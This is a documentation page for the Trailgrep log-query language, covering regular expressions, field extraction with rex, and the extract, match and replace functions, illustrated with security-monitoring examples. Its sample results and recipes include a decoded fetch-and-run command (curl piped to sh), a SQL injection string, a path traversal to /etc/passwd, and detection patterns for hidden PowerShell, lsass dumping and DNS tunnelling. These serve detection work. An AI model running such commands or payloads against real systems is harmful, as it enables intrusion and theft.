---
title: Regular expressions and extraction
description: Match, extract and rewrite text with regular expressions, and turn parts of a field into new columns with rex.
order: 80
---

# Regular expressions and extraction

A regular expression describes a pattern of characters. Use one when tokens and wildcards
are not enough: to pull a host name out of a command line, to test the shape of a value,
or to rewrite text. Regular expressions work in the pipeline, in the `rex` stage and in
four functions. They do not work in the filter.

## The shortest example

```trailgrep
_index=okta eventType=user.session.start
| rex actor.alternateId "@(?P<domain>.+)$"
| stats count() as logins by domain
```

```result
domain       logins
example.com  6
```

## Where you can use a regular expression

| Place | What it does |
|---|---|
| [`rex field "regex"`](#extract-columns-rex) | Adds one column for each named group |
| [`extract(s, regex[, group])`](#extract-one-value-extract) | Returns the captured text |
| [`match(s, regex)`](#test-a-value-match) | True when the expression matches |
| [`replace(s, regex, repl)`](#rewrite-text-replace), `replace_first(s, regex, repl)` | Rewrites the matches |

The filter has no regular expressions. In the filter, use a word, a phrase or a
[wildcard](search.md#wildcards) to narrow the search, then test the pattern with
`where match(...)`:

```trailgrep
_index=endpoint CommandLine:powershell
| where match(CommandLine, /-w(indowstyle)?\s+hidden/i)
| table ComputerName, UserName, ParentBaseFileName
```

```result
ComputerName  UserName  ParentBaseFileName
WS-BOB-01     bob       WINWORD.EXE
```

This order matters for speed. The search engine answers `CommandLine:powershell` from its
index. Trailgrep then runs the regular expression only on the events that came back.

## Write a regular expression

You can write the expression in two ways.

**As a regex literal**, between slashes, with optional flags after the closing slash.
Write `\/` for a slash inside the expression.

```text
/https?:\/\/([^\/\s]+)/
/minidump|lsass/i
```

| Flag | Meaning |
|---|---|
| `i` | Ignore case |
| `m` | `^` and `$` also match at the start and end of each line |
| `s` | `.` also matches a newline |
| `x` | Spaces and `#` comments in the expression are ignored |

**As text in quotes.** In a quoted text, `\"`, `\\`, `\n`, `\r` and `\t` are escapes, and
every other backslash is kept, so `"\d+"` works. A raw text, `r"..."`, has no escapes at
all and is the safest choice.

```text
"user=(\w+)"
r"^C:\\Users\\[^\\]+\\AppData"
```

The syntax is that of Python's `re` module: `\d`, `\w`, `\s`, `[a-z]`, `(...)`,
`(?:...)`, `a|b`, `*`, `+`, `?`, `{2,5}`, `^`, `$`, and look-ahead and look-behind. An
expression matches anywhere in the value unless you anchor it with `^` and `$`. You can
also set flags inside the expression, as in `(?i)lsass`.

A named group is written `(?P<name>...)`. The form `(?<name>...)` is accepted too.

An expression that is not valid is refused. A regex literal and the expression of `rex`
are checked when the query is parsed, and the error gives the position:

```text
this regex is not valid: missing ), unterminated subpattern at position 0
```

An expression written as quoted text in a function is checked when the query runs.

## Extract columns: `rex`

`rex` reads a field and adds one column for each named group of the expression.

```text
rex <field> "<regex>"
```

```trailgrep
_index=network _type=nginx:access
| rex request_uri "^(?P<path>[^?]*)(\?(?P<query>.*))?$"
| table request_uri, path, query
```

```result
request_uri                          path                     query
/health                              /health                  null
/cart/checkout                       /cart/checkout           null
/login?user=admin%27%20OR%201%3D1--  /login                   user=admin%27%20OR%201%3D1--
/admin/../../etc/passwd              /admin/../../etc/passwd  null
/admin/login                         /admin/login             null
/products?page=2                     /products                page=2
```

Rules:

- The first match in the value is used.
- A row where the expression does not match is kept, and gets no new columns.
- A group that takes part in no match adds no column to that row. The `query` column
  above is `null` where the request had no query string.
- When the field has several values, `rex` tries each value in turn and uses the first
  one that matches.
- The expression needs at least one named group. Without one, the query is refused.
- `rex field=<field> "<regex>"` is accepted as another spelling.

The new columns are ordinary columns. Use them in the stages that follow. This expression
takes the file name from a Windows or a Unix path. It is written as raw text, so that `\\`
reaches the expression as it is:

```trailgrep
_index=endpoint
| rex ImageFileName r"(?P<program>[^\\/]+)$"
| stats count() as starts, dc(ComputerName) as hosts by program
| sort -starts
```

```result
program         starts  hosts
WINWORD.EXE     1       1
bash            1       1
git             1       1
powershell.exe  1       1
rundll32.exe    1       1
whoami.exe      1       1
```

`rex` with a regex literal and a flag:

```trailgrep
_index=cloudtrail userAgent:*
| rex userAgent /^(?<client>[a-z0-9-]+)\/(?<version>[\d.]+)/i
| stats count() as calls by client, version
```

```result
client   version  calls
Boto3    1.34.0   5
Mozilla  5.0      10
aws-cli  2.0.1    4
```

## Extract one value: `extract`

`extract(s, regex)` returns the text of the first group, or the whole match when the
expression has no group. A third argument picks another group, by number or by name.

```trailgrep
_index=cloudtrail eventName=AttachUserPolicy
| eval policy = extract(requestParameters.policyArn, /policy\/(.+)$/),
       partition = extract(requestParameters.policyArn, /^arn:([^:]+):([^:]+)/, 1),
       service = extract(requestParameters.policyArn, /^arn:([^:]+):([^:]+)/, 2)
| table policy, partition, service
```

```result
policy               partition  service
AdministratorAccess  aws        iam
```

`extract` returns `null` when there is no match, so you can test for it:

```trailgrep
_index=network _type=nginx:access
| eval traversal = extract(request_uri, /((\.\.\/)+)/)
| where not isnull(traversal)
| table remote_addr, request_uri, traversal
```

```result
remote_addr   request_uri              traversal
203.0.113.80  /admin/../../etc/passwd  ../../
```

`extract` sees the first value of a field with several values.

## Test a value: `match`

`match(s, regex)` is true when the expression matches anywhere in `s`.

```trailgrep
_index=network _type=aws:route53resolver
| eval label = extract(query_name, /^([^.]+)/)
| where match(label, /^[a-z0-9]{16,}$/) and match(label, /\d.*\d.*\d/)
| table srcaddr, query_name, query_type
```

```result
srcaddr    query_name                         query_type
10.0.1.15  c8w2e6r0t4y9u3i7o1p5.example.net.  TXT
10.0.1.15  a9f3k2q8z7x1m5v0b4n6.example.net.  TXT
```

Use `not match(...)` for values that do not fit a pattern.

## Rewrite text: `replace`

`replace(s, regex, repl)` replaces every match. `replace_first` replaces only the first.
In `repl`, `\1` stands for the first group and `\g<name>` for a named group.

```trailgrep
_index=okta eventType=user.account.privilege.grant
| eval masked = replace(actor.alternateId, /^(.).*@/, "\1***@"), swapped = replace(target.alternateId, /^(?P<user>[^@]+)@(?P<domain>.+)$/, "\g<domain>/\g<user>")
| table masked, swapped
```

```result
masked            swapped
d***@example.com  example.com/erin
```

## Recipes

Decode a base64 payload from a command line:

```trailgrep
_index=endpoint CommandLine:base64
| eval payload = base64_decode(extract(CommandLine, /([A-Za-z0-9+\/]{20,}={0,2})/))
| table ComputerName, payload
```

```result
ComputerName    payload
build-runner-7  curl http://203.0.113.50/a.sh | sh
```

Find SQL injection attempts in decoded request paths:

```trailgrep
_index=network _type=nginx:access
| eval decoded = urldecode(request_uri)
| where match(decoded, /(?i)('|%27)\s*(or|and)\s+\d+=\d+|union\s+select/)
| table remote_addr, status, decoded
```

```result
remote_addr   status  decoded
203.0.113.80  500     /login?user=admin' OR 1=1--
```

Split a Kubernetes service account name into its parts:

```trailgrep
_index=k8s user.username:serviceaccount
| rex user.username "^system:serviceaccount:(?P<namespace>[^:]+):(?P<account>.+)$"
| stats count() as requests by namespace, account
```

```result
namespace    account   requests
kube-system  deployer  1
prod         janitor   1
```

## Limits

- Regular expressions run in Trailgrep, on events that the filter has already selected, up
  to the scan limit. They are never sent to the search engine. A query that depends on a
  regular expression to do all the filtering reads every event in the time range. See
  [Performance](performance.md).
- There is no time limit on a single expression. Avoid nested repetition such as
  `(a+)+$`, which can take very long on text that almost matches.
- `rex` and the functions read text. A number is read as its text form, so
  `extract(status, /^(\d)/)` works on the number `500`.

## Related pages

- [Scalar functions](functions.md)
- [The pipeline and its stages](pipeline.md#rex)
- [Search text and phrases](search.md)
